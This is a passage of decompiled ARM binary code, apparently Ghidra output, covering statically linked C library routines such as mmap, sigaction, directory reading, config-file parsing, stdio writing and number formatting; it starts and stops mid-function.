  if (*(code **)(iVar14 + DAT_0001f8ac) != (code *)0x0) {
    puVar7 = (undefined4 *)(**(code **)(iVar14 + DAT_0001f8ac))();
    *puVar7 = 0;
  }
  iVar16 = _setjmp(&_Stack_190);
  if (iVar16 == 0) {
    iVar16 = __aeabi_read_tp();
    local_88 = *(undefined4 *)(iVar16 + -0x410);
    puVar7 = *(undefined4 **)(iVar14 + DAT_0001f878);
    local_84 = *(undefined4 *)(iVar16 + -0x414);
    *(__jmp_buf_tag **)(iVar16 + -0x410) = &_Stack_190;
    iVar14 = (*param_1)(param_2,param_3,*puVar7);
  }
  else {
    (**(code **)(iVar14 + DAT_0001f8b0))();
    puVar18 = *(uint **)(iVar14 + DAT_0001f8b4);
    do {
      uVar11 = *puVar18;
      iVar14 = uVar11 - 1;
      puVar9 = puVar18;
      do {
        uVar13 = *puVar9;
        bVar19 = uVar11 <= uVar13;
        if (uVar13 != uVar11) break;
        (*(code *)&SUB_ffff0fc0)(uVar11,iVar14);
        iVar14 = extraout_r1;
        puVar9 = extraout_r2;
        uVar13 = uVar11;
      } while (!bVar19);
    } while (uVar13 != uVar11);
    if (uVar13 != 1) {
      software_interrupt(0);
    }
    iVar14 = 0;
  }
  exit(iVar14);
}

// ---- mmap @ 0001f8bc ----

void * mmap(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off_t __offset)

{
  int iVar1;
  int extraout_r2;
  undefined4 extraout_r2_00;
  int extraout_r3;
  
  if ((__offset & 0xfffU) == 0) {
    software_interrupt(0);
    if ((void *)0xfffff000 < __addr) {
      iVar1 = __aeabi_read_tp(__addr,__len,-(int)__addr,*(undefined4 *)(DAT_0001f934 + 0x1f918));
      *(undefined4 *)(iVar1 + extraout_r3) = extraout_r2_00;
      __addr = (void *)0xffffffff;
    }
  }
  else {
    iVar1 = __aeabi_read_tp(__addr,__len,DAT_0001f930);
    __addr = (void *)0xffffffff;
    *(undefined4 *)(iVar1 + *(int *)(extraout_r2 + 0x1f8e4)) = 0x16;
  }
  return __addr;
}

// ---- __syscall_error @ 0001f938 ----

undefined4 __syscall_error(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  iVar1 = __aeabi_read_tp(param_1,param_2,*(undefined4 *)(DAT_0001f960 + 0x1f94c),param_1);
  *(int *)(iVar1 + extraout_r2) = -extraout_r3;
  return 0xffffffff;
}

// ---- sigaction @ 0001f964 ----

int sigaction(int __sig,sigaction *__act,sigaction *__oact)

{
  int iVar1;
  int iVar2;
  undefined1 auStack_24 [4];
  uint local_20;
  ulong local_1c;
  
  iVar2 = DAT_0001f9e0 + 0x1f978;
  if ((__act != (sigaction *)0x0) && (((__act->sa_mask).__val[0] & 0x4000000) == 0)) {
    memcpy(auStack_24,__act,0x14);
    iVar1 = DAT_0001f9e4;
    if ((local_20 & 4) == 0) {
      iVar1 = DAT_0001f9e8;
    }
    local_1c = *(ulong *)(iVar2 + iVar1);
    local_20 = local_20 | 0x4000000;
    __act = (sigaction *)auStack_24;
  }
  iVar2 = __syscall_rt_sigaction(__sig,__act,__oact,8);
  return iVar2;
}

// ---- _setjmp @ 0001f9ec ----

int _setjmp(__jmp_buf_tag *__env)

{
  int iVar1;
  
  iVar1 = __sigsetjmp(__env,0);
  return iVar1;
}

// ---- __default_sa_restorer @ 0001f9f8 ----

void __default_sa_restorer(void)

{
  software_interrupt(0);
  software_interrupt(0);
  (*(code *)&LAB_ffff0fe0)();
  return;
}

// ---- __default_rt_sa_restorer @ 0001fa04 ----

void __default_rt_sa_restorer(void)

{
  software_interrupt(0);
  (*(code *)&LAB_ffff0fe0)();
  return;
}

// ---- __aeabi_read_tp @ 0001fa10 ----

void __aeabi_read_tp(void)

{
  (*(code *)&LAB_ffff0fe0)();
  return;
}

// ---- __syscall_rt_sigaction @ 0001fa20 ----

uint __syscall_rt_sigaction(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001fa5c);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1fa4c)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- _exit @ 0001fa60 ----

void _exit(int __status)

{
  int iVar1;
  int iVar2;
  int extraout_r2;
  int extraout_r2_00;
  undefined8 uVar3;
  
  iVar2 = DAT_0001fac4;
  iVar1 = DAT_0001fac0;
  do {
    do {
      software_interrupt(0);
      if (0xfffff000 < (uint)__status) {
        uVar3 = __aeabi_read_tp(__status,__status,__status);
        __status = (int)((ulonglong)uVar3 >> 0x20);
        *(int *)((int)uVar3 + *(int *)(iVar1 + 0x1fa98)) = -extraout_r2;
      }
      software_interrupt(0);
    } while ((uint)__status < 0xfffff001);
    uVar3 = __aeabi_read_tp(__status,__status,__status);
    __status = (int)((ulonglong)uVar3 >> 0x20);
    *(int *)((int)uVar3 + *(int *)(iVar2 + 0x1fabc)) = -extraout_r2_00;
  } while( true );
}

// ---- fstat @ 0001fac8 ----

int fstat(int __fd,stat *__buf)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  undefined1 auStack_70 [104];
  
  software_interrupt(0);
  if ((uint)__fd < 0xfffff001) {
    if (__fd == 0) {
      __xstat32_conv(auStack_70,__buf,0);
    }
  }
  else {
    iVar1 = __aeabi_read_tp();
    __fd = -1;
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1fafc)) = -extraout_r2;
  }
  return __fd;
}

// ---- __getdents @ 0001fb2c ----

uint __getdents(uint param_1,uint param_2)

{
  undefined1 uVar1;
  int iVar2;
  size_t sVar3;
  undefined4 extraout_r2;
  int extraout_r3;
  uint uVar4;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    if (param_1 != 0xffffffff) {
      uVar4 = param_2 + param_1;
      while( true ) {
        if (uVar4 <= param_2) break;
        uVar1 = *(undefined1 *)(param_2 + *(ushort *)(param_2 + 8) + -1);
        sVar3 = strlen((char *)(param_2 + 10));
        memmove(param_2 + 0xb,(char *)(param_2 + 10),sVar3 + 1);
        *(undefined1 *)(param_2 + 10) = uVar1;
        param_2 = param_2 + *(ushort *)(param_2 + 8);
      }
    }
  }
  else {
    iVar2 = __aeabi_read_tp(param_1,param_2,-param_1,*(undefined4 *)(DAT_0001fbc8 + 0x1fb58));
    param_1 = 0xffffffff;
    *(undefined4 *)(iVar2 + extraout_r3) = extraout_r2;
  }
  return param_1;
}

// ---- getdtablesize @ 0001fbcc ----
int getdtablesize(void)

{
  int iVar1;
  rlimit local_10;
  
  iVar1 = getrlimit(RLIMIT_NOFILE,&local_10);
  if (iVar1 < 0) {
    local_10.rlim_cur = 0x100;
  }
  return local_10.rlim_cur;
}

// ---- getegid @ 0001fbf8 ----
__gid_t getegid(void)

{
  __gid_t in_r0;
  
  software_interrupt(0);
  return in_r0;
}

// ---- geteuid @ 0001fc0c ----
__uid_t geteuid(void)

{
  __uid_t in_r0;
  
  software_interrupt(0);
  return in_r0;
}

// ---- getgid @ 0001fc20 ----
__gid_t getgid(void)

{
  __gid_t in_r0;
  
  software_interrupt(0);
  return in_r0;
}

// ---- getpagesize @ 0001fc34 ----
int getpagesize(void)

{
  int iVar1;
  
  iVar1 = **(int **)(DAT_0001fc54 + 0x1fc44 + DAT_0001fc58);
  if (iVar1 == 0) {
    iVar1 = 0x1000;
  }
  return iVar1;
}

// ---- getrlimit @ 0001fc5c ----
int getrlimit(__rlimit_resource_t __resource,rlimit *__rlimits)

{
  int iVar1;
  undefined4 extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < __resource) {
    iVar1 = __aeabi_read_tp(__resource,__rlimits,-__resource,*(undefined4 *)(DAT_0001fc90 + 0x1fc80)
                           );
    *(undefined4 *)(iVar1 + extraout_r3) = extraout_r2;
    __resource = ~RLIMIT_CPU;
  }
  return __resource;
}

// ---- gettimeofday @ 0001fc94 ----

int gettimeofday(timeval *__tv,__timezone_ptr_t __tz)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if ((timeval *)0xfffff000 < __tv) {
    iVar1 = __aeabi_read_tp(__tv,__tz,__tv,DAT_0001fcd0);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1fcc0)) = -extraout_r2;
    __tv = (timeval *)0xffffffff;
  }
  return (int)__tv;
}

// ---- getuid @ 0001fcd4 ----
__uid_t getuid(void)

{
  __uid_t in_r0;
  
  software_interrupt(0);
  return in_r0;
}

// ---- mremap @ 0001fce8 ----

void * mremap(void *__addr,size_t __old_len,size_t __new_len,int __flags,...)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if ((void *)0xfffff000 < __addr) {
    iVar1 = __aeabi_read_tp(__addr,__old_len,__addr,DAT_0001fd28);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1fd18)) = -extraout_r2;
    __addr = (void *)0xffffffff;
  }
  return __addr;
}

// ---- munmap @ 0001fd2c ----

int munmap(void *__addr,size_t __len)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if ((void *)0xfffff000 < __addr) {
    iVar1 = __aeabi_read_tp(__addr,__len,__addr,DAT_0001fd68);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1fd58)) = -extraout_r2;
    __addr = (void *)0xffffffff;
  }
  return (int)__addr;
}

// ---- __syscall_nanosleep @ 0001fd6c ----

uint __syscall_nanosleep(uint param_1,undefined4 param_2)

{
  int iVar1;
  int extraout_r2;
  int extraout_r3;
  
  software_interrupt(0);
  if (0xfffff000 < param_1) {
    iVar1 = __aeabi_read_tp(param_1,param_2,param_1,DAT_0001fda8);
    *(int *)(iVar1 + *(int *)(extraout_r3 + 0x1fd98)) = -extraout_r2;
    param_1 = 0xffffffff;
  }
  return param_1;
}

// ---- nanosleep @ 0001fdac ----

int nanosleep(timespec *__requested_time,timespec *__remaining)

{
  int iVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001fe04 + 0x1fdbc + DAT_0001fe08) == 0) {
    iVar1 = __syscall_nanosleep();
    return iVar1;
  }
  uVar2 = __libc_enable_asynccancel();
  iVar1 = __syscall_nanosleep(__requested_time,__remaining);
  __libc_disable_asynccancel(uVar2);
  return iVar1;
}

// ---- sbrk @ 0001fe0c ----

void * sbrk(intptr_t __delta)

{
  int iVar1;
  void *pvVar2;
  int iVar3;
  int iVar4;
  
  iVar3 = DAT_0001fe74;
  iVar4 = DAT_0001fe70 + 0x1fe20;
  if (((*(int *)(iVar4 + DAT_0001fe74) == 0) && (iVar1 = brk((void *)0x0), iVar1 < 0)) ||
     ((pvVar2 = *(void **)(iVar4 + iVar3), __delta != 0 &&
      (iVar3 = brk((void *)((int)pvVar2 + __delta)), iVar3 < 0)))) {
    pvVar2 = (void *)0xffffffff;
  }
  return pvVar2;
}

// ---- times @ 0001fe78 ----

clock_t times(tms *__buffer)

{
  software_interrupt(0);
  return (clock_t)__buffer;
}

// ---- readdir64 @ 0001fe8c ----

dirent64 * readdir64(DIR *__dirp)

{
  __off64_t _Var1;
  int iVar2;
  int iVar3;
  int iVar4;
  dirent64 *pdVar5;
  int iVar6;
  undefined1 auStack_28 [20];
  
  iVar6 = DAT_0001ff64 + 0x1fea0;
  (**(code **)(iVar6 + DAT_0001ff6c))
            (auStack_28,*(undefined4 *)(iVar6 + DAT_0001ff68),__dirp + 0x18);
  (**(code **)(iVar6 + DAT_0001ff70))(__dirp + 0x18);
  do {
    if (*(uint *)(__dirp + 8) <= *(uint *)(__dirp + 4)) {
      iVar2 = __getdents64(*(undefined4 *)__dirp,*(undefined4 *)(__dirp + 0xc),
                           *(undefined4 *)(__dirp + 0x14));
      if (iVar2 < 1) {
        pdVar5 = (dirent64 *)0x0;
        break;
      }
      *(int *)(__dirp + 8) = iVar2;
      *(undefined4 *)(__dirp + 4) = 0;
    }
    iVar4 = *(int *)(__dirp + 4);
    pdVar5 = (dirent64 *)(iVar4 + *(int *)(__dirp + 0xc));
    iVar2 = *(int *)(iVar4 + *(int *)(__dirp + 0xc));
    iVar3 = *(int *)((int)&pdVar5->d_ino + 4);
    _Var1 = pdVar5->d_off;
    *(uint *)(__dirp + 4) = (uint)pdVar5->d_reclen + iVar4;
    *(int *)(__dirp + 0x10) = (int)_Var1;
  } while (iVar2 == 0 && iVar3 == 0);
  (**(code **)(iVar6 + DAT_0001ff74))(auStack_28,1);
  return pdVar5;
}

// ---- __GI_config_read @ 0001ff78 ----

int __GI_config_read(undefined4 *param_1,int *param_2,uint param_3,byte *param_4)

{
  char cVar1;
  void *pvVar2;
  char *pcVar3;
  size_t sVar4;
  FILE *__stream;
  uint uVar5;
  int iVar6;
  uint uVar7;
  byte *pbVar8;
  byte *pbVar9;
  int iVar10;
  uint uVar11;
  byte *__accept;
  bool bVar12;
  
  if (param_1 != (undefined4 *)0x0) {
    uVar11 = param_3 & 0xff;
    __accept = param_4 + 1;
    do {
      do {
        if (param_1[1] == 0) {
          if (param_1[4] == 0) {
            param_1[4] = 0x51;
          }
          if (param_1[2] == 0) {
            param_1[2] = uVar11 * 4 + 1;
          }
          pvVar2 = malloc(param_1[4] + param_1[2]);
          param_1[1] = pvVar2;
          if (pvVar2 == (void *)0x0) {
            return 0;
          }
          param_1[5] = param_1[5] | 1;
        }
        param_1[3] = param_1[1] + param_1[2];
        iVar10 = 0;
        while( true ) {
          while( true ) {
            pcVar3 = fgets((char *)(iVar10 + param_1[3]),param_1[4] - iVar10,(FILE *)*param_1);
            if (pcVar3 == (char *)0x0) {
              memset((void *)param_1[3],0,param_1[4]);
              return 0;
            }
            pcVar3 = (char *)param_1[3];
            sVar4 = strlen(pcVar3 + iVar10);
            iVar10 = iVar10 + sVar4;
            pcVar3 = strchr(pcVar3,10);
            if (pcVar3 == (char *)0x0) break;
            cVar1 = *pcVar3;
            *pcVar3 = cVar1 + -1;
            iVar6 = iVar10 + -1;
            if ((char)(cVar1 + -1) != '\\') goto LAB_00020144;
            iVar10 = iVar10 + -2;
          }
          if (param_1[5] == 0) break;
          iVar6 = param_1[4];
          param_1[4] = iVar6 + 0x1000;
          pvVar2 = realloc((void *)param_1[1],iVar6 + 0x1000 + param_1[2]);
          param_1[3] = (int)pvVar2 + param_1[2];
          param_1[1] = pvVar2;
        }
        do {
          __stream = (FILE *)*param_1;
          if (__stream->_chain == (_IO_FILE *)0x0) {
            uVar5 = fgetc(__stream);
          }
          else {
            pbVar8 = (byte *)__stream->_IO_write_base;
            if (pbVar8 < __stream->_IO_write_end) {
              uVar5 = (uint)*pbVar8;
              __stream->_IO_write_base = (char *)(pbVar8 + 1);
            }
            else {
              uVar5 = fgetc_unlocked(__stream);
            }
          }
          iVar6 = iVar10;
        } while (uVar5 != 10 && uVar5 != 0xffffffff);
LAB_00020144:
        if (iVar6 == -1) {
          return 0;
        }
        pbVar8 = (byte *)param_1[3];
        if ((param_3 & 0x20000) != 0) {
          sVar4 = strspn((char *)pbVar8,(char *)__accept);
          pbVar8 = pbVar8 + sVar4;
        }
      } while ((*pbVar8 == 0) || (*param_4 == *pbVar8));
      pvVar2 = (void *)param_1[1];
      *param_2 = (int)pvVar2;
      memset(pvVar2,0,uVar11 * 4);
      iVar10 = 0;
      while (uVar5 = (uint)*pbVar8, uVar5 != 0) {
        uVar7 = (uint)*param_4;
        bVar12 = SBORROW4(uVar7,uVar5);
        iVar6 = uVar7 - uVar5;
        if (uVar7 != uVar5) {
          bVar12 = SBORROW4(iVar10,uVar11);
          iVar6 = iVar10 - uVar11;
        }
        if (iVar6 < 0 == bVar12) break;
        *(byte **)(*param_2 + iVar10 * 4) = pbVar8;
        if ((iVar10 == uVar11 - 1) && ((param_3 & 0x40000) != 0)) {
          pbVar9 = (byte *)strchrnul((char *)pbVar8,(uint)*param_4);
          if ((param_3 & 0x20000) != 0) {
            while (pcVar3 = strchr((char *)__accept,(uint)pbVar9[-1]), pcVar3 != (char *)0x0) {
              pbVar9 = pbVar9 + -1;
            }
          }
        }
        else {
          pbVar9 = __accept;
          if (*param_4 != 0) {
            pbVar9 = param_4;
          }
          sVar4 = strcspn((char *)pbVar8,(char *)pbVar9);
          pbVar9 = pbVar8 + sVar4;
        }
        pbVar8 = pbVar9;
        if (*param_4 == *pbVar9) {
          *pbVar9 = 0;
        }
        else if (*pbVar9 != 0) {
          pbVar8 = pbVar9 + 1;
          *pbVar9 = 0;
        }
        if ((param_3 & 0x10000) != 0) {
          sVar4 = strspn((char *)pbVar8,(char *)__accept);
          pbVar8 = pbVar8 + sVar4;
        }
        iVar10 = iVar10 + 1;
      }
      if ((int)((param_3 & 0xff00) >> 8) <= iVar10) {
        return iVar10;
      }
    } while ((param_3 & 0x100000) == 0);
  }
  return 0;
}

// ---- __GI_config_close @ 000202a0 ----

void __GI_config_close(undefined4 *param_1)

{
  if (param_1 != (undefined4 *)0x0) {
    fclose((FILE *)*param_1);
    if (param_1[5] != 0) {
      free((void *)param_1[1]);
    }
    free(param_1);
  }
  return;
}

// ---- __GI_config_open @ 000202d4 ----

undefined4 * __GI_config_open(char *param_1)

{
  FILE *pFVar1;
  undefined4 *puVar2;
  
  pFVar1 = fopen(param_1,(char *)(DAT_00020314 + 0x202e4 + DAT_00020318));
  if (pFVar1 == (FILE *)0x0) {
    puVar2 = (undefined4 *)0x0;
  }
  else {
    puVar2 = (undefined4 *)calloc(1,0x18);
    if (puVar2 != (undefined4 *)0x0) {
      *puVar2 = pFVar1;
    }
  }
  return puVar2;
}

// ---- wcrtomb @ 0002031c ----

size_t wcrtomb(char *__s,wchar_t __wc,mbstate_t *__ps)

{
  size_t sVar1;
  char acStack_20 [16];
  wchar_t *local_10;
  wchar_t local_c;
  
  if (__s == (char *)0x0) {
    __s = acStack_20;
    __wc = L'\0';
  }
  local_10 = &local_c;
  local_c = __wc;
  sVar1 = wcsnrtombs(__s,&local_10,1,0x10,__ps);
  if (sVar1 == 0) {
    sVar1 = 1;
  }
  return sVar1;
}

// ---- wcsrtombs @ 00020370 ----

size_t wcsrtombs(char *__dst,wchar_t **__src,size_t __len,mbstate_t *__ps)

{
  size_t sVar1;
  
  sVar1 = wcsnrtombs(__dst,__src,0xffffffff,__len,__ps);
  return sVar1;
}

// ---- wcsnrtombs @ 00020394 ----

size_t wcsnrtombs(char *__dst,wchar_t **__src,size_t __nwc,size_t __len,mbstate_t *__ps)

{
  size_t sVar1;
  wchar_t *pwVar2;
  int extraout_r2;
  wchar_t wVar3;
  int iVar4;
  char *pcVar5;
  char local_20 [20];
  
  pcVar5 = local_20;
  if ((wchar_t **)__dst == __src || __dst == (char *)0x0) {
    if (__dst == (char *)0x0) {
      __len = 0xffffffff;
      iVar4 = 0;
    }
    else {
      iVar4 = 0;
      pcVar5 = local_20;
    }
  }
  else {
    iVar4 = 1;
    pcVar5 = __dst;
  }
  if (__nwc <= __len) {
    __len = __nwc;
  }
  pwVar2 = *__src;
  sVar1 = __len;
  do {
    if (sVar1 == 0) {
LAB_00020430:
      if (pcVar5 != local_20) {
        *__src = pwVar2;
      }
      return __len - sVar1;
    }
    wVar3 = *pwVar2;
    pwVar2 = pwVar2 + 1;
    if (0x7f < (uint)wVar3) {
      iVar4 = __aeabi_read_tp(sVar1,__src,DAT_0002044c);
      *(undefined4 *)(iVar4 + *(int *)(extraout_r2 + 0x20404)) = 0x54;
      return 0xffffffff;
    }
    *pcVar5 = (char)wVar3;
    if ((wVar3 & 0xffU) == 0) {
      pwVar2 = (wchar_t *)0x0;
      goto LAB_00020430;
    }
    pcVar5 = pcVar5 + iVar4;
    sVar1 = sVar1 - 1;
  } while( true );
}

// ---- __stdio_WRITE @ 00020450 ----

uint __stdio_WRITE(ushort *param_1,char *param_2,uint param_3)

{
  char cVar1;
  ssize_t sVar2;
  int iVar3;
  uint uVar4;
  size_t __n;
  char *pcVar5;
  int extraout_r3;
  uint uVar6;
  
  uVar6 = param_3;
  while( true ) {
    if (uVar6 == 0) {
      return param_3;
    }
    __n = uVar6;
    if ((int)uVar6 < 0) {
      __n = 0x7fffffff;
    }
    sVar2 = write(*(int *)(param_1 + 2),param_2,__n);
    if (sVar2 < 0) break;
    param_2 = param_2 + sVar2;
    uVar6 = uVar6 - sVar2;
  }
  *param_1 = *param_1 | 8;
  iVar3 = __aeabi_read_tp();
  iVar3 = *(int *)(iVar3 + *(int *)(extraout_r3 + 0x204ac));
  if (iVar3 != 4 && iVar3 != 0xb) {
    return param_3;
  }
  pcVar5 = *(char **)(param_1 + 4);
  uVar4 = *(int *)(param_1 + 6) - (int)pcVar5;
  if (uVar4 != 0) {
    if (uVar6 <= uVar4) {
      uVar4 = uVar6;
    }
    do {
      cVar1 = *param_2;
      param_2 = param_2 + 1;
      *pcVar5 = cVar1;
      if ((cVar1 == '\n') && ((*param_1 & 0x100) != 0)) break;
      uVar4 = uVar4 - 1;
      pcVar5 = pcVar5 + 1;
    } while (uVar4 != 0);
    *(char **)(param_1 + 8) = pcVar5;
    uVar6 = uVar6 - ((int)pcVar5 - *(int *)(param_1 + 4));
  }
  return param_3 - uVar6;
}

// ---- __stdio_fwrite @ 0002052c ----

uint __stdio_fwrite(void *param_1,uint param_2,ushort *param_3)

{
  ushort uVar1;
  int iVar2;
  void *pvVar3;
  uint uVar4;
  
  uVar1 = *param_3;
  if ((uVar1 & 0x200) == 0) {
    iVar2 = *(int *)(param_3 + 8);
    if (*(int *)(param_3 + 2) == -2) {
      uVar4 = *(int *)(param_3 + 6) - iVar2;
      if (param_2 < uVar4) {
        uVar4 = param_2;
      }
      memcpy(iVar2,param_1,uVar4);
      *(uint *)(param_3 + 8) = *(int *)(param_3 + 8) + uVar4;
      return param_2;
    }
    if (param_2 <= (uint)(*(int *)(param_3 + 6) - iVar2)) {
      memcpy(iVar2,param_1,param_2);
      *(uint *)(param_3 + 8) = *(int *)(param_3 + 8) + param_2;
      if ((*param_3 & 0x100) == 0) {
        return param_2;
      }
      pvVar3 = memrchr(param_1,10,param_2);
      if (pvVar3 == (void *)0x0) {
        return param_2;
      }
      uVar4 = __stdio_wcommit(param_3);
      if (uVar4 == 0) {
        return param_2;
      }
      if (param_2 <= uVar4) {
        uVar4 = param_2;
      }
      param_1 = (void *)((int)param_1 + (param_2 - uVar4));
      pvVar3 = memchr(param_1,10,uVar4);
      if (pvVar3 == (void *)0x0) {
        return param_2;
      }
      iVar2 = (int)param_1 + (uVar4 - (int)pvVar3);
      *(int *)(param_3 + 8) = *(int *)(param_3 + 8) - iVar2;
      return param_2 - iVar2;
    }
    if ((iVar2 != *(int *)(param_3 + 4)) && (iVar2 = __stdio_wcommit(param_3), iVar2 != 0)) {
      return uVar1 & 0x200;
    }
  }
  uVar4 = __stdio_WRITE(param_3,param_1,param_2);
  return uVar4;
}

// ---- __stdio_trans2w_o @ 0002066c ----

uint __stdio_trans2w_o(FILE *param_1,ushort param_2)

{
  ushort uVar1;
  int iVar2;
  char *pcVar3;
  int extraout_r3;
  
  uVar1 = (ushort)param_1->_flags;
  if ((param_2 & uVar1) == 0) {
    if ((uVar1 & 0x880) == 0) {
      *(ushort *)&param_1->_flags = param_2 | uVar1;
      goto LAB_00020690;
    }
  }
  else {
LAB_00020690:
    uVar1 = (ushort)param_1->_flags;
    if ((uVar1 & 0x20) == 0) {
      if ((uVar1 & 3) != 0) {
        if (((uVar1 & 4) == 0) &&
           ((param_1->_IO_write_ptr != param_1->_IO_write_base || ((uVar1 & 2) != 0)))) {
          if ((uVar1 & 0x400) == 0) {
            iVar2 = 1;
          }
          else {
            iVar2 = 2;
          }
          iVar2 = fseek(param_1,uVar1 & 4,iVar2);
          if (iVar2 != 0) goto LAB_000206b0;
        }
        pcVar3 = param_1->_IO_read_end;
        *(ushort *)&param_1->_flags = (ushort)param_1->_flags & 0xfffc;
        param_1->_IO_write_ptr = pcVar3;
        param_1->_IO_write_end = pcVar3;
        param_1->_IO_write_base = pcVar3;
      }
      uVar1 = (ushort)param_1->_flags;
      *(ushort *)&param_1->_flags = uVar1 | 0x40;
      if ((uVar1 & 0xb00) != 0) {
        return 0;
      }
      param_1->_IO_buf_base = param_1->_IO_read_base;
      return uVar1 & 0xb00;
    }
  }
  iVar2 = __aeabi_read_tp();
  *(undefined4 *)(iVar2 + *(int *)(extraout_r3 + 0x206ac)) = 9;
LAB_000206b0:
  *(ushort *)&param_1->_flags = (ushort)param_1->_flags | 8;
  return 0xffffffff;
}

// ---- _load_inttype @ 00020748 ----

ulonglong _load_inttype(uint param_1,ulonglong *param_2,int param_3)

{
  uint uVar1;
  
  if (param_3 < 0) {
    if ((param_1 & 0x800) == 0) {
      uVar1 = (uint)*param_2;
      if (param_1 == 0x100) {
        uVar1 = (uint)(char)uVar1;
      }
      else if (param_1 == 0x200) {
        uVar1 = (uint)(short)uVar1;
      }
      return (longlong)(int)uVar1;
    }
  }
  else if ((param_1 & 0x800) == 0) {
    uVar1 = (uint)*param_2;
    if (param_1 == 0x100) {
      uVar1 = uVar1 & 0xff;
    }
    else if (param_1 == 0x200) {
      uVar1 = uVar1 & 0xffff;
    }
    return (ulonglong)uVar1;
  }
  return *param_2;
}

// ---- _store_inttype @ 000207bc ----

void _store_inttype(undefined4 *param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  if (param_2 == 0x100) {
    *(char *)param_1 = (char)param_3;
    return;
  }
  if (param_2 != 0x800) {
    if (param_2 == 0x200) {
      *(short *)param_1 = (short)param_3;
    }
    else {
      *param_1 = param_3;
    }
    return;
  }
  *param_1 = param_3;
  param_1[1] = param_4;
  return;
}

// ---- _uintmaxtostr @ 000207e8 ----

char * _uintmaxtostr(char *param_1,undefined4 param_2,int param_3,int param_4,int param_5,
                    char param_6)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  uint extraout_r1_02;
  uint extraout_r1_03;
  uint uVar4;
  int iVar5;
  char *pcVar6;
  int iVar7;
  bool bVar8;
  
  if ((param_5 < 0) && (param_5 = -param_5, param_4 < 0)) {
    bVar8 = param_3 != 0;
    param_3 = -param_3;
    param_4 = -(param_4 + (uint)bVar8);
    bVar8 = true;
  }
  else {
    bVar8 = false;
  }
  *param_1 = '\0';
  iVar2 = __aeabi_uidiv(0xffffffff,param_5);
  __aeabi_uidivmod(0xffffffff,param_5);
  iVar7 = extraout_r1 + 1;
  if (iVar7 == param_5) {
    iVar7 = 0;
    iVar2 = iVar2 + 1;
  }
  do {
    pcVar6 = param_1;
    if (param_4 == 0) {
      __aeabi_uidivmod(param_3,param_5);
      param_3 = __aeabi_uidiv(param_3,param_5);
      uVar4 = extraout_r1_03;
    }
    else {
      __aeabi_uidivmod(param_4,param_5);
      param_4 = __aeabi_uidiv(param_4,param_5);
      __aeabi_uidivmod(param_3,param_5);
      iVar5 = iVar7 * extraout_r1_00 + extraout_r1_01;
      iVar3 = __aeabi_uidiv(param_3,param_5);
      param_3 = __aeabi_uidiv(iVar5,param_5);
      param_3 = iVar2 * extraout_r1_00 + iVar3 + param_3;
      __aeabi_uidivmod(iVar5,param_5);
      uVar4 = extraout_r1_02;
    }
    param_1 = pcVar6 + -1;
    cVar1 = (char)uVar4 + '0';
    if (9 < uVar4) {
      cVar1 = (char)uVar4 + param_6;
    }
    *param_1 = cVar1;
  } while (param_3 != 0 || param_4 != 0);
  if (bVar8) {
    param_1 = pcVar6 + -2;
    *param_1 = '-';
  }
  return param_1;
}

// ---- _fpmaxtostr @ 00020944 ----
int _fpmaxtostr(undefined4 param_1,undefined4 param_2,undefined4 param_3,uint param_4,int *param_5,
               code *param_6)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  char extraout_r1;
  char extraout_r1_00;
  byte *pbVar6;
  byte *pbVar7;
  byte *pbVar8;
  byte *pbVar9;
  int *piVar10;
  byte bVar12;
  uint uVar13;
  int iVar14;
  uint uVar15;
  undefined4 uVar16;
  char *pcVar17;
  char *pcVar18;
  int *piVar19;
  int iVar20;
  uint uVar21;
  char cVar22;
  int iVar23;
  byte *pbVar24;
  int iVar25;
  int iVar26;
  undefined4 *puVar27;
  bool bVar28;
  undefined8 uVar29;
  undefined8 uVar30;
  byte *local_c0;
  int local_bc;
  int local_b4;
  uint local_b0;
  char *local_ac;
  undefined4 local_a8;
  int local_a4;
  byte *local_a0;
  int local_9c;
  byte *local_98;
  byte *local_94;
  int local_90;
  int local_8c;
  int local_88;
  int local_84 [12];
  byte local_53 [3];
  byte abStack_50 [16];
  byte abStack_40 [2];
  char local_3e;
  char local_32 [8];
  byte local_2a [6];
  int *piVar11;
  
  uVar30 = CONCAT44(param_4,param_3);
  uVar21 = (uint)*(byte *)(param_5 + 2);
  bVar28 = (uVar21 | 0x20) == 0x61;
  local_3e = 'e';
  iVar25 = *param_5;
  uVar13 = param_4;
  if (bVar28) {
    uVar13 = uVar21 + 6;
  }
  local_bc = param_5[1];
  if (bVar28) {
    uVar21 = uVar13 & 0xff;
  }
  iVar26 = DAT_00021118 + 0x209a4;
  if (iVar25 < 0) {
    iVar25 = 6;
  }
  local_32[4] = 0;
  if ((param_5[3] & 2U) == 0) {
    if ((param_5[3] & 1U) != 0) {
      local_32[4] = 0x20;
    }
  }
  else {
    local_32[4] = 0x2b;
  }
  local_a0 = (byte *)0x0;
  local_32[5] = 0;
  iVar2 = __aeabi_dcmpeq(param_3,param_4,param_3,param_4);
  if (iVar2 == 0) {
    local_a0 = (byte *)0x8;
LAB_00020ab0:
    param_5[4] = 0x20;
    local_a8 = 0x70;
    local_a4 = 3;
    if (uVar21 < 0x61) {
      local_a0 = (byte *)((int)local_a0 + 4);
